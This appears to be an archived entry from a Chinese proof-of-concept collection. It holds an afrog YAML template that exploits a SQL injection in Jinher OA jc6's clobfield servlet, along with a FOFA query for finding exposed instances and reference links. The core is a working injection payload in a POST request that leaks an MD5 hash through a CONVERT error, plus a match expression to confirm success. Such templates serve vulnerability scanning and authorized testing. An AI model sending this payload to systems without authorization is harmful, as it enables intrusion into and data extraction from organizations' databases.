---
title: 'jinher-jc6-clobfield-sqli: 金和 OA clobfield SQL 注入'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinher-jc6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-jc6-clobfield-sqli.yaml
biupoc_url: https://poc.biu.life/ti/5wcGtbVqaavOSczDc3B-tL1YKQSJ3TZGkKtFpnLP-lCbG_nemmWPKLV6lEKFSKZlF0-TNNYZrsDrgikkNlH9USjminbKbszxXUiw
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wudijun/jhOA_sqli
- https://blog.csdn.net/sugxvxuysv/article/details/135852739
- https://cn-sec.com/archives/2316346.html
- https://gitee.com/hxyue/POC1/blob/main/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# jinher-jc6-clobfield-sqli: 金和 OA clobfield SQL 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5wcGtbVqaavOSczDc3B-tL1YKQSJ3TZGkKtFpnLP-lCbG_nemmWPKLV6lEKFSKZlF0-TNNYZrsDrgikkNlH9USjminbKbszxXUiw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher-jc6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="金和协同管理平台" || app="金和网络-金和OA" || body="src=\"/c6/WebResource.axd"

## PoC

```yaml
id: jinher-jc6-clobfield-sqli

info:
  name: 金和 OA clobfield SQL 注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: title="金和协同管理平台" || app="金和网络-金和OA" || body="src=\"/c6/WebResource.axd"
  reference:
    - https://mp.weixin.qq.com/s/WGHmYrJ1G6aE-CxDUZzPCg
  tags: jinher,oa,sqli
  created: 2024/02/29

set:
  randInt: randomInt(1000000000, 9999999999)
rules:
  r0:
    request:
      method: POST
      path: /jc6/servlet/clobfield
      body: key=readClob&sImgname=filename&sTablename=FC_ATTACH&sKeyname=djbh&sKeyvalue=11' and CONVERT(int,(select%20sys.fn_sqlvarbasetostr(HashBytes(%27MD5%27,%27{{randInt}}%27))))=1 and ''='
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(randInt))))
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-jc6-clobfield-sqli-金和-oa-clobfield-sql-注入.yaml`](../../pocs/2025/2025_jinher-jc6-clobfield-sqli-金和-oa-clobfield-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-jc6-clobfield-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/wudijun/jhOA_sqli
- https://blog.csdn.net/sugxvxuysv/article/details/135852739
- https://cn-sec.com/archives/2316346.html
- https://gitee.com/hxyue/POC1/blob/main/%E9%87%91%E5%92%8COA%20jc6%20clobfield%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
